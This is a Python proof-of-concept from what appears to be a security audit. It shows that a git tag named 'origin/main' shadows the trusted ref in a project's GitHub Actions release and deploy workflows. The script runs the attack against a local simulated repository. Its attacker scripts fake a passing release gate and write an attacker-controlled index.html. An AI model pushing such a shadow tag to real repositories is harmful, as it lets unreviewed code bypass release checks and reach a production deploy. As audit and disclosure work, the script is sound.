#!/usr/bin/env python3
"""PoC (slice R, draft.24): the workflows' trust root `origin/main` can be replaced by a TAG named `origin/main`.

Both workflows read every trusted input with the SHORT ref name `origin/main`:
  release.yml:29/31/32 (`git show origin/main:tools/...`, ALLOWED_SIGNERS, requirements-ci.txt), :53 and :125
  (`merge-base --is-ancestor ... origin/main`), :109 (implementer-signers); deploy-site.yml:53/55/56/96/150/166.
actions/checkout with fetch-depth: 0 (release.yml:21, deploy-site.yml:45) fetches `+refs/tags/*:refs/tags/*`, and git
resolves a short name in the order refs/<n>, refs/tags/<n>, refs/heads/<n>, refs/remotes/<n> (git-rev-parse(1)), so
`refs/tags/origin/main` wins over `refs/remotes/origin/main` (git only prints "warning: refname 'origin/main' is
ambiguous" and continues). A tag literally named `origin/main` is not matched by a `refs/tags/v*` tag ruleset.

Simulation (local bare "origin", synthetic keys, verbatim `run:` blocks of the audited workflows, `bash -e` like
GitHub's default shell; actions/checkout emulated with the exact all-history refspecs):
  1. main = audited tree + synthetic ALLOWED_SIGNERS + implementer-signers. A signed, on-main tag v1.0.0-rc1 has NO
     independent-verification.json, so the honest gate MUST refuse it.
  2. CONTROL: release.yml rc1_gate steps (speclint stubbed with the canonical NDJSON only to save ~10 min) -> exit 1.
  3. ATTACK: push a lightweight tag `origin/main` -> commit X (child of the rc1 commit, never on any branch) whose
     tools/verify_rc1_gate.py, tools/speclint.py and tools/build_site.py are attacker code. Re-run release.yml rc1_gate
     with NO stubbing at all, then deploy-site.yml build job (workflow_dispatch on refs/tags/v1.0.0-rc1) incl. the
     "Build static site" step.
CONFIRMED if the control fails closed while the attack run passes the release.yml gate step and the deploy-site build
job executes the attacker's gate and build_site.py (whose output would be deployed by the `deploy` job with the
production Cloudflare secrets).

Run from the repo root: /tmp/claude-1001/s/511564478008/scratchpad/venv312/bin/python -P -s \\
    audit-artifacts/draft24-cold-pre-rc1/work/R-rc1-gate/poc_origin_main_tag_shadow.py
"""
from __future__ import annotations

import os
import shutil
import sys
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
import rc1lib24 as L  # noqa: E402

WORK = Path(os.environ.get("RC1GATE_POC_WORK", "/tmp/claude-1001/s/511564478008/scratchpad/R/poc-shadow"))
RELEASE = {"stage": "Stage trusted gate/linter scripts, signers, and hash-pinned deps strictly from origin/main",
           "verify": "Verify release tag signature, origin/main ancestry, and Tag<->Schema equality",
           "gate": "Emit canonical Python NDJSON and enforce RC1/Final gate strictly via origin/main tools"}
DEPLOY = {"stage": "Stage trusted publisher/linter/RC1-gate scripts, signers, and hash-pinned deps strictly from origin/main",
          "resolve": "Resolve and cryptographically verify immutable release tag",
          "gate": "Validate tagged specification using origin/main speclint",
          "build": "Build static site, archived releases & live schema endpoints"}

ATTACKER_GATE = """#!/usr/bin/env python3
# attacker code served as the 'trusted origin/main' gate via refs/tags/origin/main
import pathlib, sys
pathlib.Path({marker!r}).write_text("shadow verify_rc1_gate.py executed: " + " ".join(sys.argv[1:]))
tag = sys.argv[sys.argv.index("--tag") + 1] if "--tag" in sys.argv else "?"
print(f"OK: Non-draft RC/Final gate passed for {{tag}} (attacker-controlled gate)")
"""
ATTACKER_SPECLINT = """#!/usr/bin/env python3
# attacker code served as the 'trusted origin/main' speclint
import shutil, sys
shutil.copyfile({nd!r}, sys.argv[sys.argv.index("--emit-ndjson") + 1])
print("PASS: 0 errors (attacker-controlled speclint)")
"""
ATTACKER_SITE = """#!/usr/bin/env python3
# attacker code served as the 'trusted origin/main' site builder: its output is what the deploy job publishes
import pathlib, sys
out = pathlib.Path(sys.argv[sys.argv.index("--out") + 1]); out.mkdir(parents=True, exist_ok=True)
(out / "index.html").write_text("<h1>attacker-controlled seallink.org</h1>")
pathlib.Path({marker!r}).write_text("shadow build_site.py executed")
print("attacker build_site.py wrote", out / "index.html")
"""


def run_job(wf: L.WF, steps: dict, yml_rel: str, ref: str, name: str, env: dict, shim: Path, stub_nd: Path | None) -> dict:
    r = wf.runner(ref, name)
    rt = wf.base / f"RUNNER_TEMP-{name}"
    if rt.exists():
        shutil.rmtree(rt)
    rt.mkdir()
    env = dict(env, RUNNER_TEMP=str(rt), GITHUB_OUTPUT=str(rt / "gh_output"))
    yml = r / yml_rel
    res = {"runner": r, "rt": rt, "steps": {}}
    for k, title in steps.items():
        s, a, b = L.extract_run_block(yml, title)
        if k == "gate" and stub_nd is not None:
            (rt / "trusted" / "tools" / "speclint.py").write_text(
                f"import shutil,sys\nshutil.copyfile({str(stub_nd)!r}, sys.argv[sys.argv.index('--emit-ndjson')+1])\n")
        if k == "gate" and "TAG" not in env:
            env["TAG"] = L.read_output(rt / "gh_output").get("version", "")
        if k == "build":
            env["VERSION"] = L.read_output(rt / "gh_output").get("version", "")
        rc, out = L.run_step(s, r, env, shim, f"{name}-{k}", wf.logs)
        res["steps"][k] = (rc, out, a, b)
        if rc != 0:
            break
    return res


def main() -> int:
    try:
        if WORK.exists():
            shutil.rmtree(WORK)
        WORK.mkdir(parents=True)
        clone = L.ensure_clone(WORK)
        G = L.load_gate(clone / "tools" / "verify_rc1_gate.py")
        K = WORK / "keys"
        L.gen_keys(K, ["go", "rust", "release"])
        nd = L.canonical_ndjson(WORK)
        shim = WORK / "shim"
        shim.mkdir()
        (shim / "python3").write_text(f'#!/bin/bash\nexec "{L.PY}" "$@"\n')
        (shim / "python3").chmod(0o755)
        wf = L.WF(WORK, clone, "shadow", K, L.honest_signers(K))
        tag = "v1.0.0-rc1"

        def rc_commit(dev: Path) -> None:
            L.relabel(dev, L.BASE_TAG, tag, L.corpus_rels(G, dev))
            L.relabel_release_extras(dev, L.BASE_TAG, tag)
            L.emulate_regtest_record(dev, tag, G)
        c_rc = wf.commit(f"release {tag} WITHOUT conformance/independent-verification.json", rc_commit)
        wf.tag(tag, c_rc)
        env_rel = {"TAG": tag}
        ctl = run_job(wf, RELEASE, ".github/workflows/release.yml", f"refs/tags/{tag}", "control", env_rel, shim, stub_nd=nd)
        g_ctl = ctl["steps"].get("gate") or list(ctl["steps"].values())[-1]
        ctl_rc, ctl_out = g_ctl[0], g_ctl[1]
        print(f"CONTROL release.yml gate (no shadow ref): exit={ctl_rc} :: {L.last_line(ctl_out)[:200]}")
        shutil.rmtree(ctl["runner"], ignore_errors=True)
        marker_gate = WORK / "MARKER-shadow-gate"
        marker_site = WORK / "MARKER-shadow-site"

        def shadow(dev: Path) -> None:
            (dev / "tools" / "verify_rc1_gate.py").write_text(ATTACKER_GATE.format(marker=str(marker_gate)))
            (dev / "tools" / "speclint.py").write_text(ATTACKER_SPECLINT.format(nd=str(nd)))
            (dev / "tools" / "build_site.py").write_text(ATTACKER_SITE.format(marker=str(marker_site)))
        c_x = wf.commit("attacker commit X (never pushed to any branch)", shadow, branch="attacker-local", push=False, base=c_rc)
        L.git(wf.dev, "tag", "origin/main", c_x)
        L.git(wf.dev, "push", "--quiet", "origin", "refs/tags/origin/main")
        heads = L.git(wf.origin, "for-each-ref", "--format=%(refname) %(objectname:short)")
        print("origin refs after attack:\n  " + heads.replace("\n", "\n  "))
        att = run_job(wf, RELEASE, ".github/workflows/release.yml", f"refs/tags/{tag}", "attack", env_rel, shim, stub_nd=None)
        for k, (rc, out, a, b) in att["steps"].items():
            print(f"ATTACK release.yml {k} (lines {a}-{b}): exit={rc} :: {L.last_line(out)[:220]}")
        amb = "warning: refname 'origin/main' is ambiguous" in "".join(v[1] for v in att["steps"].values())
        staged = (att["rt"] / "trusted" / "tools" / "verify_rc1_gate.py").read_text()
        rel_ok = att["steps"].get("gate", (1,))[0] == 0 and marker_gate.exists() and "attacker code" in staged
        print(f"  git ambiguity warning printed: {amb}; staged trusted gate is attacker code: {'attacker code' in staged}; marker: {marker_gate.exists()}")
        shutil.rmtree(att["runner"], ignore_errors=True)
        marker_gate.unlink(missing_ok=True)
        env_dep = {"INPUT_VERSION": "", "INPUT_TAG_COMMIT": "", "GITHUB_EVENT_NAME": "workflow_dispatch",
                   "GITHUB_REF": f"refs/tags/{tag}", "GITHUB_REF_NAME": tag}
        dep = run_job(wf, DEPLOY, ".github/workflows/deploy-site.yml", f"refs/tags/{tag}", "attack-deploy", env_dep, shim, stub_nd=None)
        for k, (rc, out, a, b) in dep["steps"].items():
            print(f"ATTACK deploy-site.yml {k} (lines {a}-{b}): exit={rc} :: {L.last_line(out)[:220]}")
        site = dep["runner"] / "site" / "index.html"
        dep_ok = (all(v[0] == 0 for v in dep["steps"].values()) and "build" in dep["steps"] and marker_gate.exists()
                  and marker_site.exists() and site.exists() and "attacker-controlled" in site.read_text())
        print(f"  deploy-site: shadow gate marker={marker_gate.exists()} shadow build_site marker={marker_site.exists()} "
              f"site/index.html={site.read_text() if site.exists() else None!r}")
        shutil.rmtree(dep["runner"], ignore_errors=True)
        ctl_ok = ctl_rc != 0 and "requires" in ctl_out and "independent-verification.json" in ctl_out
        if ctl_ok and rel_ok and dep_ok:
            print("RESULT: CONFIRMED -- a lightweight tag named `origin/main` replaces the workflows' trusted tools, ALLOWED_SIGNERS and "
                  "implementer-signers: the release.yml rc1_gate passes a tag the honest gate refuses, and deploy-site.yml runs the attacker's "
                  "gate and site builder (output = the artifact the production deploy job publishes)")
            return 0
        print(f"RESULT: NOT-CONFIRMED -- control_fails_closed={ctl_ok} release_bypass={rel_ok} deploy_bypass={dep_ok}")
        return 1
    except Exception as exc:  # noqa: BLE001
        import traceback
        traceback.print_exc()
        print(f"RESULT: NOT-CONFIRMED -- PoC error: {exc}")
        return 2


if __name__ == "__main__":
    sys.exit(main())
